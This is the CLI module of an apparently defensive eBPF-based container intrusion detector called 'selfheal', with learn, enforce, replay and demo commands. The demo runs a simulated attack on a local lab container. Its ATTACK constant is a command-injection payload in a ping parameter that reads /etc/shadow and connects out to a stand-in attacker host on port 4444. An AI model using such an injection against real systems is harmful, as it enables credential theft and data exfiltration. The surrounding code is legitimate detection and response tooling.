"""selfheal learn   --seconds 60 --baseline baseline.json
selfheal enforce --baseline baseline.json [--minutes 60] [--alert-only]
selfheal replay  events.jsonl --baseline baseline.json      (offline: no Docker, no root)
selfheal demo                                              (builds lab + sensor, learns, attacks, responds, cleans up)"""
from __future__ import annotations

import argparse
import json
import subprocess
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

from .baseline import Baseline
from .daemon import Daemon, Sensor, build_sensor
from .detector import Detector
from .responder import Responder

ROOT = Path(__file__).resolve().parents[2]
LAB_PORT = 8090
ATTACK = ("127.0.0.1; cat /etc/shadow > /tmp/loot; sleep 2; "
          "python3 -c \"import socket; socket.create_connection(('203.0.113.10', 4444), 3)\"")


def _start_sensor() -> Sensor:
    print("building sensor image (alpine + bpftrace)…")
    build_sensor()
    s = Sensor()
    if not s.ready.wait(60):
        raise SystemExit("sensor did not start (needs Docker with --privileged support)")
    print("✅ eBPF probes attached")
    return s


def _get(path: str, timeout: float = 5) -> str:
    try:
        return urllib.request.urlopen(f"http://127.0.0.1:{LAB_PORT}{path}", timeout=timeout).read().decode()
    except Exception as e:  # noqa: BLE001
        return f"<{type(e).__name__}>"


def _traffic(stop: threading.Event):
    while not stop.is_set():
        for p in ("/", "/health", "/ping?host=127.0.0.1", "/ping?host=localhost"):
            _get(p)
        time.sleep(0.2)


def demo(learn_s: float) -> None:
    sh = lambda *a: subprocess.run(a, capture_output=True, text=True)  # noqa: E731
    print("building lab image…")
    subprocess.run(["docker", "build", "-q", "-t", "selfheal-lab:latest", str(ROOT / "lab")], check=True,
                   capture_output=True)
    sh("docker", "rm", "-f", "selfheal-lab")
    sh("docker", "network", "create", "selfheal-net")
    subprocess.run(["docker", "run", "-d", "--name", "selfheal-lab", "--network", "selfheal-net",
                    "-p", f"127.0.0.1:{LAB_PORT}:8000", "selfheal-lab:latest"], check=True, capture_output=True)
    sensor = _start_sensor()
    try:
        d = Daemon(sensor)
        d.refresh(force=True)
        time.sleep(1)

        stop = threading.Event()
        threading.Thread(target=_traffic, args=(stop,), daemon=True).start()
        base = d.learn(learn_s)
        base.save(ROOT / "baseline.json")

        print("\n--- 5 s of normal traffic in enforcement mode (should be silent) ---")
        quiet = d.enforce(base, 5, Responder(sensor, ROOT / "incidents"))
        stop.set()
        print(f"incidents during normal traffic: {len(quiet)}")

        print(f"\n--- attacker sends: /ping?host={ATTACK}")
        attack_out: dict = {}
        threading.Thread(target=lambda: attack_out.update(r=_get("/ping?host=" + urllib.parse.quote(ATTACK), 8)),
                         daemon=True).start()
        resp = Responder(sensor, ROOT / "incidents")
        incidents = d.enforce(base, 8, resp, stop=lambda: bool(resp.handled))
        time.sleep(0.5)
        print(f"\nservice reachable?  {_get('/health', 2)}")
        for inc in incidents:
            r = json.loads((inc / "report.json").read_text())
            print(f"\nincident report: {inc.relative_to(ROOT)}/report.md")
            print(f"  timeline: {r['timeline']}   cgroup frozen: {r['cgroup_frozen']}")
            print(f"  files the attacker left: {[x for x in r['filesystem_changes'] if x.startswith('A /tmp')]}")
            conns = [e for e in r["recent_events"] if e["kind"] == "conn" and e["dest"].startswith("203.0.113.10")]
            print(f"  exfil connection to 203.0.113.10 attempted: {'YES' if conns else 'no — frozen first'}")
            print("  processes:", *[f"\n    {p['pid']:>6} {p['state'][:1]} {p['cmd'][:90]}" for p in r["processes"]])
    finally:
        sensor.close()
        sh("docker", "rm", "-f", "selfheal-lab")
        sh("docker", "network", "rm", "selfheal-net")
        print("\ncleaned up lab + sensor")


def main() -> None:
    ap = argparse.ArgumentParser(prog="selfheal")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("learn")
    p.add_argument("--seconds", type=float, default=60)
    p.add_argument("--baseline", default="baseline.json")
    p = sub.add_parser("enforce")
    p.add_argument("--baseline", default="baseline.json")
    p.add_argument("--minutes", type=float, default=60)
    p.add_argument("--alert-only", action="store_true")
    p = sub.add_parser("replay")
    p.add_argument("events")
    p.add_argument("--baseline", required=True)
    p = sub.add_parser("demo")
    p.add_argument("--learn-seconds", type=float, default=15)
    a = ap.parse_args()

    if a.cmd == "demo":
        return demo(a.learn_seconds)
    if a.cmd == "replay":
        det = Detector(Baseline.load(a.baseline))
        for line in Path(a.events).read_text().splitlines():
            ev = json.loads(line)
            f, respond = det.feed(ev.get("name", ev["container"]), ev)
            if f:
                print(f"[{f.severity}] {f.rule} {f.detail}" + ("   -> RESPOND" if respond else ""))
        return
    sensor = _start_sensor()
    try:
        d = Daemon(sensor)
        if a.cmd == "learn":
            d.learn(a.seconds).save(a.baseline)
            print(f"saved {a.baseline}")
        else:
            d.enforce(Baseline.load(a.baseline), a.minutes * 60,
                      None if a.alert_only else Responder(sensor, "incidents"))
    finally:
        sensor.close()


if __name__ == "__main__":
    main()
